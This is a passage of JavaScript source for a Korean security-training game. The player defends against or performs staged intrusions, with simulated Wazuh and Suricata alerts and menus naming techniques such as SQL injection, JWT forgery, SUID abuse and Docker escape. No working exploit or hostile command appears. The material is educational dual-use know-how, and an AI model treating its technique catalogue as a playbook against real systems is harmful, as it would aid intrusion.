    { src: 'wazuh', k: 'attack', sev: 'critical', ts: T(0), t: `** Alert ${datePre(T(0))} — ${fl.sig(c)}`, ioc: [{ type: 'user', val: tgt.u }, { type: 'cmd', val: c.flaw.win }] },
    ...stage2noise,
  ];
  const CRED_TECH = SPOT_TECH[spotK] || 'cred', FLW_TECH = FLAW_TECH[flawK] || 'sudo';
  const latNoise = c.pivot ? mkNoise(noiseN) : [];
  const stageLat = c.pivot ? [
    { src: 'suricata', k: 'attack', sev: 'high', ts: T(0), t: `[**] ET POLICY Internal SSH Session [**] [Priority: 2] {TCP} ${tgtIp} → ${c.pivotIp}:22`, ioc: [{ type: 'ip', val: c.pivotIp }] },
    ...latNoise.slice(0, Math.ceil(latNoise.length / 2)),
    { src: 'wazuh', k: 'attack', sev: 'critical', ts: T(4), t: `** Alert ${datePre(T(0))} — ${foot.u}가 내부 서버(${c.pivotHost})로 SSH 횡이동 감지`, ioc: [{ type: 'user', val: foot.u }, { type: 'ip', val: c.pivotIp }] },
    ...latNoise.slice(Math.ceil(latNoise.length / 2)),
  ] : null;
  const stages = [
    { name: '정찰', tech: 'recon', sig: stage0, q: '지금은 무슨 단계인가요?',
      acts: [{ v: 'watch', t: '관찰 · 출발지 기록', ok: true }, { v: 'lock', t: `${foot.u} 계정 즉시 잠금`, ok: false, why: '아직 정찰뿐 — 정상 사용자까지 막아요(오탐).' }, { v: 'shutdown', t: '서버 전체 차단', ok: false, why: '과잉 대응 — 서비스가 멈춰요.' }], pass: '출발지를 확보했어요. 다음 신호를 주시하세요.' },
    ...(stageExt && extDef ? [{ name: '외부 열거 차단', tech: extDef.tech, sig: stageExt, q: '외부에서 수상한 접근이 감지됐어요. 어떻게 차단할까요?',
      acts: [{ v: 'block_ext', t: extDef.act, ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: '이미 자격증명을 얻어가고 있어요 — 관찰만으론 늦어요.' }, { v: 'shutdown', t: '서버 전체 차단', ok: false, why: '과잉 대응 — 서비스가 멈춰요.' }], pass: extDef.pass }] : []),
    { name: '자격증명 접근', tech: CRED_TECH, sig: stage1, q: '창이 비밀번호를 뒤지고 있어요. 무엇을?',
      acts: [{ v: 'rotate', t: sp.act(c), ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: '곧 그 비번으로 계정을 갈아타요 — 관찰만으론 늦어요.' }, { v: 'block_ip', t: '출발지 IP 차단', ok: false, why: '이미 내부 세션 — IP 차단으론 못 막아요.' }], pass: sp.pass(c) },
    ...(c.pivot ? [{ name: '횡이동', tech: 'lateral', sig: stageLat, q: '내부 서버로 이동하고 있어요. 어떻게 막을까요?',
      acts: [{ v: 'segment', t: '내부 네트워크 세그먼트 격리 + SSH 세션 종료', ok: true }, { v: 'rotate', t: '비번 회전', ok: false, why: '이미 내부에서 새 세션을 열었어요 — 비번 회전으론 안 돼요.' }, { v: 'watch', t: '관찰', ok: false, why: '지금 권한상승 직전이에요 — 세그먼트를 끊어야 해요.' }], pass: '내부 네트워크를 격리하고 SSH 세션을 끊었어요.' }] : []),
    { name: '권한 상승', tech: FLW_TECH, sig: stage2, q: 'root가 되기 직전이에요. 마지막 방어는?',
      acts: [{ v: 'fix', t: fl.act(c), ok: true }, { v: 'rotate', t: '또 비번 회전', ok: false, why: '이미 세션 안 — 문제는 권한 설정이에요.' }, { v: 'watch', t: '관찰', ok: false, why: '다음이 flag 열람 — 지금 끊어야 해요.' }], pass: '🛡️ 권한상승 경로를 끊고 세션을 종료했어요. flag는 지켜졌어요!' },
  ];
  const extHintEntry = stageExt && extDef ? [{ d: extDef.h0 }, { d: extDef.act + ' — 이 대응을 고르세요.' }] : null;
  const latHints = c.pivot ? [{ d: `내부 SSH 세션(${c.pivotHost})이 감지됐어요. 세그먼트를 격리해서 횡이동을 차단하세요.` }, { d: '내부 네트워크 세그먼트 격리 + SSH 세션 종료 — 이 대응을 고르세요.' }] : null;
  const hintRecon = [{ d: '아직 포트 스캔·로그인 시도뿐(정찰)이에요. 여기서 계정을 잠그거나 서버를 내리면 정상 사용자까지 막는 오탐이에요.' }, { d: '"관찰·출발지 기록"을 골라 조용히 지켜봐요.' }];
  const hintCred = [{ d: sp.h0(c) + ' 정상 신호(결제·영수증·배포 등)는 건드리지 말고 이 신호만 짚어요.' }, { d: sp.act(c) + ' — 이 대응을 고르세요.' }];
  const hintFlaw = [{ d: fl.h0(c) + ' 다음이 flag 열람이에요.' }, { d: fl.act(c) + ' — 이 대응으로 끊으세요.' }];
  let hints; {
    let idx = 0;
    hints = {};
    hints[idx++] = hintRecon;
    if (extHintEntry) hints[idx++] = extHintEntry;
    hints[idx++] = hintCred;
    if (c.pivot) hints[idx++] = latHints;
    hints[idx++] = hintFlaw;
  }
  return {
    id: 'bx', random: true, daily: c.daily, seed, caseNo: c.caseNo, org, side: 'blue', lvl: 2, lvlName: c.daily ? '오늘의 사건' : '무한 작전', title: `${th.ic} ${org}`,
    brief: `【${c.daily ? '오늘의 사건 ' : '사건 #'}${c.caseNo}】 ${org} ${th.svc} 관제 당번이에요. 창이 ${foot.u} 계정으로 들어왔어요. 정상 신호 사이에서 공격만 짚어 단계마다 올바른 방어로 막으세요.`,
    rise: 2, stages, hints, codexes: ext ? ['detect', 'respond', ext.accessTech] : ['detect', 'respond'], chain: ['recon', ...(extDef ? [extDef.tech] : []), CRED_TECH, ...(c.pivot ? ['lateral'] : []), flawK === 'perm' ? 'perm' : 'sudo'], teach: CODEX.respond.c, route: (extDef ? `${ext.routeLabel} 차단 → ` : '') + (c.pivot ? `${SPOTS[spotK]} 노출 차단 → 횡이동 격리 → ${FLAWS[flawK].nm} 제거` : `${SPOTS[spotK]} 노출 차단 → ${FLAWS[flawK].nm} 제거`), pivotInfo: c.pivot ? { host: c.pivotHost, ip: c.pivotIp } : null, sol: { spot: spotK, flaw: flawK, pivot: c.pivot, extPath: ext ? ext.attackPath : null },
  };
}

function today() { const d = new Date(), p = n => String(n).padStart(2, '0'); return '' + d.getFullYear() + p(d.getMonth() + 1) + p(d.getDate()); }
function startRandom(kind, seed, opt) { const daily = kind === 'daily', s = seed || (daily ? 'D' + today() : Math.random().toString(36).slice(2, 8).toUpperCase().padEnd(6, 'X')); const m = genCase(s, Object.assign({ daily }, opt || {})); ALL_MISSIONS[m.id] = m; startMission(m.id); }
function startBlueRandom(kind, seed) { const daily = kind === 'daily', s = seed || (daily ? 'D' + today() : Math.random().toString(36).slice(2, 8).toUpperCase().padEnd(6, 'X')); const m = kind === 'liveir' ? genBlueIRCase(s, { type: 'sqli' }) : kind === 'liveir2' ? genBlueIRCase(s, { type: 'cookie' }) : kind === 'liveir3' ? genBlueIRCase(s, { type: 'bac' }) : kind === 'liveir4' ? genBlueIRCase(s, { type: 'credstuff' }) : kind === 'liveir5' ? genBlueIRCase(s, { type: 'multivector' }) : genBlueCase(s, { daily }); ALL_MISSIONS[m.id] = m; startMission(m.id); }
function openPathSel(side) {
  const PS = { side, extPath: null, flawK: null };
  const EXT_LABELS = { web_recon: '🌐 사용자 열거 [쉬움]', brute_force: '🔑 비밀번호 크랙 [쉬움]', web_login_enum: '🔍 웹 로그인 열거 [쉬움]', web_vuln: '🐛 취약점 스캔 [보통]', dir_enum: '📂 경로 탐색 [보통]', snmp_enum: '📡 SNMP 열거 [어려움]', x11_spy: '🖥️ X11 첩보 [어려움]', nfs_mount: '💾 NFS 탐색 [보통]', ftp_upload: '📤 FTP 업로드 [보통]', sqli_login: '💉 SQL Injection [보통]', sqli_union: '💉 UNION SQLi [어려움]', nosql_noauth: '🍃 NoSQL 무인증 [보통]', ldap_enum: '📒 LDAP 열거 [보통]', db_pentest: '🗄️ DB 침투 [어려움]', cookie_hijack: '🍪 쿠키 변조 [보통]', ssrf_pivot: '🔗 SSRF 내부 피벗 [어려움]', lfi_rce: '📄 LFI 파일 읽기 [어려움]', jwt_forge: '🔑 JWT 토큰 위조 [어려움]', dns_zone: '🌍 DNS Zone Transfer [어려움]' };
  const FLAW_LABELS = { all: '(ALL) sudo', cat: 'root로 쓰는 cat', perm: '느슨한 파일 권한', suid: 'SUID 바이너리', cron: 'Cron job 악용', cronrw: '⏰ Cron 지속성', docker: '🐳 Docker 탈출', solaris: '☀️ Solaris CDE (극상)', mysql_udf: '🗄️ MySQL UDF (어려움)', cap_abuse: '🧢 Capability 악용 [어려움]', path_hijack: '🛤️ PATH 하이재킹 [어려움]', passwd_write: '📝 /etc/passwd 쓰기 [어려움]', kernel: '💣 커널 익스플로잇 [어려움]' };
  // 어려움(미지 스택): 외부 경로를 미리 고르지 못하게 가린다 — 무작위 대상에서 직접 열거로 벡터를 발견.
  const extHard = side === 'red' && ((typeof G !== 'undefined' && G.diff) === 'hard');
  if (extHard) byId('psExt').innerHTML = `<div class="ps-note">🎯 어려움: 대상 스택은 <b>미지</b>입니다. 무작위 대상으로 시작해 <b>nmap·whatweb·소스 보기</b>로 직접 열거해 취약점을 찾으세요. (일부 단서는 미끼)</div>`;
  else byId('psExt').innerHTML = Object.entries(EXT_LABELS).map(([k, v]) => `<button type="button" data-ep="${k}">${v}</button>`).join('');
  byId('psFlaw').innerHTML = Object.entries(FLAW_LABELS).map(([k, v]) => `<button type="button" data-fk="${k}">${v}</button>`).join('');
  const toggle = (container, attr, val) => {
    const was = container.querySelector(`[${attr}="${val}"]`);
    const wasOn = was && was.classList.contains('on');
    container.querySelectorAll('button').forEach(b => b.classList.remove('on'));
    if (!wasOn && was) { was.classList.add('on'); return val; }
    return null;
  };
  byId('psExt').querySelectorAll('button').forEach(b => b.addEventListener('click', () => { PS.extPath = toggle(byId('psExt'), 'data-ep', b.dataset.ep); SFX.blip(); updatePsBtn(); }));
  byId('psFlaw').querySelectorAll('button').forEach(b => b.addEventListener('click', () => { PS.flawK = toggle(byId('psFlaw'), 'data-fk', b.dataset.fk); SFX.blip(); updatePsBtn(); }));
  function updatePsBtn() { byId('psGo').textContent = (PS.extPath || PS.flawK) ? '▶ 선택한 경로로 시작' : '🎲 랜덤 시작'; }
  byId('psGo').onclick = () => {
    byId('pathSel').hidden = true;
    if (side === 'red') {
      let tries = 0, seed, m;
      do {
        seed = Math.random().toString(36).slice(2, 8).toUpperCase().padEnd(6, 'X');
        m = genCase(seed, {});
        tries++;
      } while (tries < 200 && ((PS.extPath && m.extPhase && m.extPhase.attackPath !== PS.extPath) || (PS.flawK && m.sol && m.sol.flaw !== PS.flawK)));
      ALL_MISSIONS[m.id] = m; startMission(m.id);
    } else { startBlueRandom('new'); }
  };
  byId('psBack').onclick = () => { byId('pathSel').hidden = true; byId('lobby').hidden = false; };
  byId('lobby').hidden = true; byId('pathSel').hidden = false;
}
function randomDrops(drops) { // 무한 작전 보상: 누적 건수 + 처음 배운 개념 + (오늘의 사건) 하루 1회 토큰·연속 기록
  const def = M.def, blue = def.side === 'blue'; G.ops = (G.ops || 0) + 1; drops.push({ di: blue ? '🛡️' : '📁', b: `${def.org} 사건 ${blue ? '방어' : '해결'}`, s: `무한 작전 누적 ${G.ops}건` });
  def.codexes.forEach(c => { if (unlock(G.codex, c)) drops.push(codexDrop(c)); });
  if (M.trapped && unlock(G.codex, 'decoy')) drops.push(codexDrop('decoy'));
  if (def.daily && gainTokens('d_' + def.side + '_' + def.seed, 1)) {
    const dl = G.daily || {}, t = today();
    if (dl.last !== t) { const y = new Date(Date.now() - 864e5), p = n => String(n).padStart(2, '0'), yest = '' + y.getFullYear() + p(y.getMonth() + 1) + p(y.getDate()); G.daily = { last: t, streak: dl.last === yest ? (dl.streak || 0) + 1 : 1 }; }
    drops.push({ di: '⚡', b: '통찰 토큰 +1', s: '오늘의 사건 첫 해결' }, { di: '🔥', b: `연속 ${G.daily.streak}일`, s: '내일도 새 사건이 열려요' });
  }
}

/* ───────── 도전장: 내가 꾸민 요새를 친구가 턴다 ─────────
   방패가 보안 예산 안에서 어디를 막고 어디를 남길지 고르면, 그 선택이 짧은 코드가 된다(서버 없이 공유).
   코드 = 사건 번호 5자 + 설정 3자 + 검산 1자. 헷갈리는 글자(0·O·1·I·L)는 쓰지 않는다. */
const CH_ABC = '23456789ABCDEFGHJKMNPQRSTUVWXYZ', CH_S = ['memo', 'conf', 'hist', 'script'], CH_F = ['all', 'cat', 'perm', 'suid', 'cron', 'docker'], CH_COST = { close: 1, decoy: 1, flaw: 2 }, CH_BUDGET = 5;
const CH_INFO = {
  memo: ['홈 폴더 메모', '메모에 적어 둔 임시 비번'], conf: ['설정 파일', '설정 파일 주석의 공용 비번'], hist: ['명령 기록', '지난 명령에 섞여 남은 비번'], script: ['백업 스크립트', '스크립트에 박아 둔 비번'],
  all: ['(ALL) sudo', '무엇이든 root로 실행되는 권한'], cat: ['root로 쓰는 cat', '어떤 파일이든 root로 읽는 권한'], perm: ['느슨한 파일 권한', '보석 파일이 다른 계정에도 읽힘'],
  suid: ['SUID 바이너리', 'setuid 바이너리로 root 파일을 읽을 수 있음'], cron: ['Cron job 악용', 'root cron 스크립트를 변조할 수 있음'], docker: ['Docker 탈출', 'docker 그룹으로 호스트 파일을 열 수 있음'],
};
function chNum(n, len) { let s = ''; for (let i = 0; i < len; i++) { s = CH_ABC[n % 31] + s; n = Math.floor(n / 31); } return s; }
function chVal(s) { let n = 0; for (const ch of s) { const v = CH_ABC.indexOf(ch); if (v < 0) return -1; n = n * 31 + v; } return n; }
function chSum(s) { let h = 7; for (let i = 0; i < s.length; i++) h += (CH_ABC.indexOf(s[i]) + 1) * (i + 1); return CH_ABC[h % 31]; } // 31은 소수 — 한 글자 오타·자리 바꿈을 모두 잡는다
function fmtCode(c) { return c.slice(0, 5) + '-' + c.slice(5); }
function packChallenge(seed, cfg) {
  let n = 0; CH_S.forEach((k, i) => { const st = cfg.decoy.includes(k) ? 2 : cfg.open.includes(k) ? 1 : 0; n |= st << (2 * i); }); CH_F.forEach((k, i) => { if (cfg.flaws.includes(k)) n |= 1 << (8 + i); });
  const body = seed + chNum(n, 3); return body + chSum(body);
}
function unpackChallenge(raw) { // 잘못된 코드면 null
  const s = String(raw || '').toUpperCase().replace(/[^0-9A-Z]/g, ''); if (s.length !== 9 || chSum(s.slice(0, 8)) !== s[8]) return null;
  const n = chVal(s.slice(5, 8)); if (n < 0 || n >= 16384 || chVal(s.slice(0, 5)) < 0) return null;
  const open = [], decoy = []; for (let i = 0; i < CH_S.length; i++) { const st = (n >> (2 * i)) & 3; if (st === 3) return null; if (st === 1) open.push(CH_S[i]); else if (st === 2) decoy.push(CH_S[i]); }
  const flaws = CH_F.filter((k, i) => n & (1 << (8 + i)));
  return open.length && flaws.length ? { seed: s.slice(0, 5), cfg: { open, decoy, flaws }, code: s } : null;
}
function startChallenge(ch) { const m = genCase(ch.seed, { cfg: ch.cfg, code: ch.code }); ALL_MISSIONS[m.id] = m; startMission(m.id); }
function challengeLink(code) { return location.origin + location.pathname + '?c=' + code; }
function copyText(t, okMsg) { // 클립보드(막혀 있으면 임시 입력칸으로)
  const done = () => toast(okMsg || '복사했어요');
  const fallback = () => { const a = document.createElement('textarea'); a.value = t; a.style.cssText = 'position:fixed;opacity:0'; document.body.appendChild(a); a.select(); try { document.execCommand('copy'); done(); } catch (e) { toast('복사하지 못했어요. 직접 선택해 복사해 주세요.', true); } a.remove(); };
  if (navigator.clipboard && navigator.clipboard.writeText) navigator.clipboard.writeText(t).then(done, fallback); else fallback();
}
// 요새 꾸미기 — 자리마다 열림(실제 비번)/막음(비움)/미끼(가짜 비번), 허점은 열림/수리
const FG = { seed: '', spot: {}, fixed: {} };
function forgeReset() { FG.spot = { memo: 'open', conf: 'open', hist: 'open', script: 'open' }; FG.fixed = {}; }
function forgeCfg() { const open = [], decoy = []; CH_S.forEach(k => { if (FG.spot[k] === 'open') open.push(k); else if (FG.spot[k] === 'decoy') decoy.push(k); }); return { open, decoy, flaws: CH_F.filter(k => !FG.fixed[k]) }; }
function forgeCost() { let c = 0; CH_S.forEach(k => { if (FG.spot[k] !== 'open') c += 1; }); return c + Object.keys(FG.fixed).length * CH_COST.flaw; }
function openForge(reroll) {
  if (reroll || !FG.seed) { FG.seed = Array.from({ length: 5 }, () => CH_ABC[Math.floor(Math.random() * 31)]).join(''); forgeReset(); }
  byId('lobby').hidden = true; byId('forge').hidden = false; byId('fMsg').textContent = ''; renderForge();
}
function seg(opts, cur, attr) { return '<span class="seg">' + opts.map(o => `<button type="button" ${attr}="${o.v}" class="${cur === o.v ? 'on' : ''}" aria-pressed="${cur === o.v}">${o.t}</button>`).join('') + '</span>'; }
function renderForge() {
  const c = caseCore(FG.seed), cost = forgeCost(), cfg = forgeCfg(), code = packChallenge(FG.seed, cfg);
  byId('fOrg').textContent = `${c.th.ic} ${c.org} · ${c.th.svc}`;
  byId('fBudget').innerHTML = '보안 예산 ' + Array.from({ length: CH_BUDGET }, (_, i) => `<i class="${i < cost ? 'used' : ''}"></i>`).join('') + ` <b>${CH_BUDGET - cost}</b> 남음`;
  byId('fLeaks').innerHTML = CH_S.map(k => `<div class="frow"><span class="fnm"><b>${esc(CH_INFO[k][0])}</b><small>${esc(CH_INFO[k][1])}</small></span>` + seg([{ v: 'open', t: '🔓 열림' }, { v: 'closed', t: '🔒 막음' }, { v: 'decoy', t: '🍯 미끼' }], FG.spot[k], `data-spot="${k}" data-st`) + '</div>').join('');
  byId('fFlaws').innerHTML = CH_F.map(k => `<div class="frow"><span class="fnm"><b>${esc(CH_INFO[k][0])}</b><small>${esc(CH_INFO[k][1])}</small></span>` + seg([{ v: '0', t: '🔓 열림' }, { v: '1', t: '🔧 수리 (2)' }], FG.fixed[k] ? '1' : '0', `data-flaw="${k}" data-fix`) + '</div>').join('');
  byId('fSum').textContent = `공격자에게 남는 길: 비번 ${cfg.open.length}곳 열림${cfg.decoy.length ? ` · 🍯 미끼 ${cfg.decoy.length}곳` : ''} · 허점 ${cfg.flaws.length}개`;
  byId('fCode').textContent = fmtCode(code); byId('fCode').dataset.code = code;
}
function forgeSetSpot(k, st) {
  const msg = m => { byId('fMsg').textContent = m; SFX.err(); };
  if (FG.spot[k] === st) return;
  if (st !== 'open') {
    if (FG.spot[k] === 'open' && CH_S.filter(x => FG.spot[x] === 'open').length <= 1) return msg('비번이 새는 곳을 전부 막을 순 없어요 — 적어도 한 곳은 열어 둬야 승부가 돼요.');
    const delta = (st === 'open' ? 0 : 1) - (FG.spot[k] === 'open' ? 0 : 1); if (forgeCost() + delta > CH_BUDGET) return msg('예산이 모자라요. 다른 곳을 열어 예산을 되찾으세요.');
  }
  FG.spot[k] = st; byId('fMsg').textContent = ''; SFX.blip(); renderForge();
}
function forgeSetFlaw(k, fix) {
  const msg = m => { byId('fMsg').textContent = m; SFX.err(); };
  if (!!FG.fixed[k] === fix) return;
  if (fix) { if (CH_F.filter(x => !FG.fixed[x]).length <= 1) return msg('권한 허점을 전부 고칠 순 없어요 — 적어도 하나는 남겨야 승부가 돼요.'); if (forgeCost() + CH_COST.flaw > CH_BUDGET) return msg('예산이 모자라요. 허점 수리는 예산 2가 들어요.'); FG.fixed[k] = 1; }
  else delete FG.fixed[k];
  byId('fMsg').textContent = ''; SFX.blip(); renderForge();
}
function challengeShare(lost, stats) { // 결과를 도전장 주인에게 돌려보낼 글
  const d = M.def; return `🏰 창과 방패 도전장 ${fmtCode(d.code)} · ${d.org}\n${lost ? '🚨 발각 — 요새가 버텼어요' : '🏴 침투 성공'} · ${stats}${M.trapped ? ' · 🍯 미끼에 걸림' : ''} · 난이도 ${M.diff.label}\n나도 도전 → ${challengeLink(d.code)}`;
}

/* ───────── Three.js 작전실 배경 ───────── */
let renderer, scene, camera; const clock = new THREE.Clock(); let flagMesh, monitors = [], rings = [], camDrift = 0, shake = 0, alarm = 0, dangerOn = false, RM = window.SSKit ? SSKit.reduced() : false;
const RED_C = new THREE.Color(0xe8553f);
function Mt(c, o) { return new THREE.MeshStandardMaterial(Object.assign({ color: c, roughness: .9, metalness: .1 }, o || {})); }
function initScene() {
  renderer = new THREE.WebGLRenderer({ canvas: byId('stage'), antialias: true });
  renderer.setPixelRatio(Math.min(2, devicePixelRatio || 1)); renderer.outputEncoding = THREE.sRGBEncoding;
  scene = new THREE.Scene(); scene.background = new THREE.Color(0x070a0f); scene.fog = new THREE.Fog(0x070a0f, 14, 34);
  camera = new THREE.PerspectiveCamera(46, innerWidth / innerHeight, .1, 120); camera.position.set(0, 7.5, 12); camera.lookAt(0, 2.2, -2);
  scene.add(new THREE.HemisphereLight(0x2a3550, 0x05070b, .5));
  const key = new THREE.DirectionalLight(0x6f86b8, .5); key.position.set(5, 12, 7); scene.add(key);
  // 바닥
  const floor = new THREE.Mesh(new THREE.BoxGeometry(40, .5, 34), Mt(0x11151d, { roughness: 1 })); floor.position.y = -.25; scene.add(floor);
  const grid = new THREE.GridHelper(40, 32, 0x1b2230, 0x12161f); grid.position.y = .02; scene.add(grid);
  // 책상 + 모니터 벽(관제탑 느낌)
  const desk = new THREE.Mesh(new THREE.BoxGeometry(10, .4, 2.4), Mt(0x1a2130)); desk.position.set(0, 1.6, 1.5); scene.add(desk);
  const cols = [0x4fb3e8, 0x6fd49a, 0xf2b33d, 0xe8553f];
  for (let i = 0; i < 5; i++) {
    const x = -4.6 + i * 2.3, c = cols[i % 4];
    const scr = new THREE.Mesh(new THREE.PlaneGeometry(1.9, 1.15), new THREE.MeshBasicMaterial({ color: c })); scr.material.transparent = true; scr.material.opacity = .32;
    scr.position.set(x, 3.4, -3.4); scene.add(scr);
    const frame = new THREE.Mesh(new THREE.BoxGeometry(2.05, 1.3, .12), Mt(0x0c1018)); frame.position.set(x, 3.4, -3.5); scene.add(frame);
    const gl = new THREE.PointLight(c, .5, 7, 2); gl.position.set(x, 3.4, -2.8); scene.add(gl); monitors.push({ scr, gl, b: Math.random() * 6, c });
  }
  // 보석(flag) 받침 — 목표
  const ped = new THREE.Mesh(new THREE.CylinderGeometry(.7, .9, 1.4, 16), Mt(0x222a38)); ped.position.set(0, .7, -1); scene.add(ped);
  flagMesh = new THREE.Mesh(new THREE.OctahedronGeometry(.6), new THREE.MeshStandardMaterial({ color: 0xffd36a, emissive: 0xf2b33d, emissiveIntensity: .8, metalness: .4, roughness: .2 }));
  flagMesh.position.set(0, 2.1, -1); scene.add(flagMesh);
  const flagLight = new THREE.PointLight(0xffd36a, 1, 8, 2); flagLight.position.set(0, 2.3, -1); scene.add(flagLight);
  // 보석을 감싼 고리 3개 — 창에겐 잠금, 방패에겐 방어선. 목표/게이지에 따라 풀리고 달아오른다
  for (let i = 0; i < 3; i++) {
    const r = new THREE.Mesh(new THREE.TorusGeometry(1.0 + i * .27, .03, 8, 56), new THREE.MeshBasicMaterial({ color: 0x4fb3e8, transparent: true, opacity: .8 }));
    r.position.set(0, 2.1, -1); r.rotation.x = Math.PI / 2 + (i - 1) * .55; r.userData = { live: 1, sp: (.5 + i * .25) * (i % 2 ? -1 : 1) }; scene.add(r); rings.push(r);
  }
  resize(); addEventListener('resize', resize);
}
function setRings(n) { rings.forEach((r, i) => { r.userData.live = i < n ? 1 : 0; }); } // 바깥 고리부터 풀린다
function ringTint(hex) { rings.forEach(r => r.material.color.setHex(hex)); }
function ringHeat(v) { rings.forEach(r => r.material.color.setHex(0x4fb3e8).lerp(RED_C, Math.min(1, v))); }
function resize() { camera.aspect = innerWidth / innerHeight; camera.updateProjectionMatrix(); renderer.setSize(innerWidth, innerHeight); }
function animate() {
  requestAnimationFrame(animate); const dt = Math.min(.05, clock.getDelta()), t = clock.elapsedTime, k = Math.min(1, dt * 5);
  if (flagMesh) { flagMesh.rotation.y += dt * (RM ? .15 : .8); flagMesh.position.y = 2.1 + (RM ? 0 : Math.sin(t * 1.4) * .12); }
  alarm = Math.max(0, alarm - dt * 1.6); const a = Math.max(RM ? 0 : alarm, dangerOn ? (RM ? .5 : .5 + Math.sin(t * 6) * .2) : 0);
  monitors.forEach(m => { const f = RM ? .42 : .25 + (Math.sin(t * 2 + m.b) * .5 + .5) * .35; m.scr.material.opacity = f + a * .3; m.scr.material.color.setHex(m.c).lerp(RED_C, a); m.gl.color.copy(m.scr.material.color); m.gl.intensity = .3 + f + a * .6; });
  rings.forEach(r => { const u = r.userData; const sp = RM ? u.sp * .15 : u.sp; r.rotation.z += dt * sp; r.rotation.y += dt * sp * .6; r.position.y = flagMesh.position.y;
    r.scale.setScalar(r.scale.x + ((u.live ? 1 : 2.4) - r.scale.x) * k); r.material.opacity += ((u.live ? .8 : 0) - r.material.opacity) * k; r.visible = r.material.opacity > .02; });
  if (!RM) camDrift += dt; camera.position.x = Math.sin(camDrift * .12) * 1.4; camera.position.y = 7.5;
  if (shake > 0) { shake = Math.max(0, shake - dt * 2.5); if (!RM) camera.position.x += (Math.random() - .5) * shake * .5; if (!RM) camera.position.y += (Math.random() - .5) * shake * .35; }
  camera.lookAt(0, 2.2, -2); renderer.render(scene, camera);
}
function setDanger(on) { dangerOn = on; byId('vignette').classList.toggle('danger', on); if (flagMesh) flagMesh.material.emissive.setHex(on ? 0xe8553f : 0xf2b33d); }

/* ───────── 배경음악(무겁고 어두운 조사실) ───────── */
const AU = { ctx: null, on: true, master: null, timer: null, step: 0 };
function audioInit() { if (AU.ctx) return; try { const C = window.AudioContext || window.webkitAudioContext; AU.ctx = new C(); AU.master = AU.ctx.createGain(); AU.master.gain.value = .5; AU.master.connect(AU.ctx.destination);
  // 저음 드론
  const filt = AU.ctx.createBiquadFilter(); filt.type = 'lowpass'; filt.frequency.value = 220; const dg = AU.ctx.createGain(); dg.gain.value = AU.on ? .12 : 0; filt.connect(dg); dg.connect(AU.master); AU.drone = dg;
  [36.7, 37.1, 55].forEach(f => { const o = AU.ctx.createOscillator(); o.type = 'sawtooth'; o.frequency.value = f; o.connect(filt); o.start(); }); } catch (e) { AU.ctx = null; } }
function tone(f, dur, type, vol, slide, delay) { if (!AU.ctx || !AU.on) return; const t = AU.ctx.currentTime + (delay || 0), o = AU.ctx.createOscillator(), g = AU.ctx.createGain(); o.type = type || 'sine'; o.frequency.setValueAtTime(f, t); if (slide) o.frequency.exponentialRampToValueAtTime(slide, t + dur); g.gain.setValueAtTime(0, t); g.gain.linearRampToValueAtTime(vol || .15, t + .02); g.gain.exponentialRampToValueAtTime(.0005, t + dur); o.connect(g); g.connect(AU.master); o.start(t); o.stop(t + dur + .05); }
// 느리고 어두운 단조 진행(조사실): 낮은 현+가끔 울리는 종소리 같은 고음
const DARK = [[55, 65.4, 82.4], [49, 61.7, 73.4], [43.6, 55, 65.4], [49, 58.3, 73.4]];
function bgmTick() { if (!AU.ctx) return; const ch = DARK[Math.floor(AU.step / 2) % DARK.length], beat = AU.step % 2;
  if (beat === 0) { tone(ch[0], 4, 'sine', .14); tone(ch[1], 3.6, 'triangle', .05); }
  tone(ch[1 + beat] * 2, 1.6, 'sine', .035, null, .3);
  if (AU.step % 8 === 5) tone(ch[2] * 4, 2.2, 'sine', .03); // 멀리서 울리는 소리
  AU.step++; }
function startBGM() { if (!AU.ctx || AU.timer) return; bgmTick(); AU.timer = setInterval(bgmTick, 1700); }
function toggleSound() { AU.on = !AU.on; if (AU.drone) AU.drone.gain.value = AU.on ? .12 : 0; if (AU.master) AU.master.gain.value = AU.on ? .5 : 0; byId('sound').textContent = AU.on ? '🔊' : '🔇'; syncPauseUI(); }

// 효과음 — 전부 짧은 합성음
const SFX = {
  key: () => tone(1250, .025, 'square', .012),
  enter: () => tone(520, .05, 'triangle', .05),
  blip: () => tone(880, .05, 'sine', .045),
  go: () => { tone(196, .5, 'sawtooth', .06, 98); tone(392, .3, 'triangle', .06, null, .12); },
  err: () => tone(170, .18, 'sawtooth', .07, 110),
  bad: () => tone(140, .34, 'sawtooth', .1, 70),
  ok: () => { tone(523, .12, 'triangle', .09); tone(784, .22, 'triangle', .09, null, .09); },
  alarm: () => { tone(740, .11, 'square', .045); tone(555, .15, 'square', .045, null, .12); },
  brk: () => { tone(1400, .28, 'triangle', .07, 320); tone(90, .3, 'sine', .13, 50); },
  beat: () => { tone(62, .12, 'sine', .22, 42); tone(62, .12, 'sine', .15, 42, .17); },
  win: () => [392, 523, 659, 784].forEach((f, i) => tone(f, .36, 'triangle', .09, null, i * .11)),
  lose: () => [220, 185, 147, 110].forEach((f, i) => tone(f, .5, 'sawtooth', .07, null, i * .16)),
};

/* ───────── 전체화면 유지 ───────── */
function wantFS() { try { if (localStorage.getItem('ss_fs') === '1' && !document.fullscreenElement) { const el = document.documentElement; (el.requestFullscreen || el.webkitRequestFullscreen || (() => {})).call(el).catch(() => {}); } } catch (e) {} }
function toggleFS() { try { if (document.fullscreenElement) { document.exitFullscreen(); localStorage.setItem('ss_fs', '0'); } else { document.documentElement.requestFullscreen().catch(() => {}); localStorage.setItem('ss_fs', '1'); } } catch (e) {} }

/* ───────── 공통 UI ───────── */
let toastT; function toast(msg, bad) { const e = byId('toast'); e.textContent = msg; e.className = 'toast' + (bad ? ' bad' : ''); e.hidden = false; clearTimeout(toastT); toastT = setTimeout(() => e.hidden = true, Math.min(6000, 2200 + msg.length * 45)); }
function renderHud() { byId('hud').innerHTML = `<span>⚡ 통찰 ${G.tokens}</span><span>🎖️ 훈장 ${G.medals}</span><span>📖 ${Object.keys(G.codex).filter(id => CODEX[id]).length}/${Object.keys(CODEX).length}</span>`; }
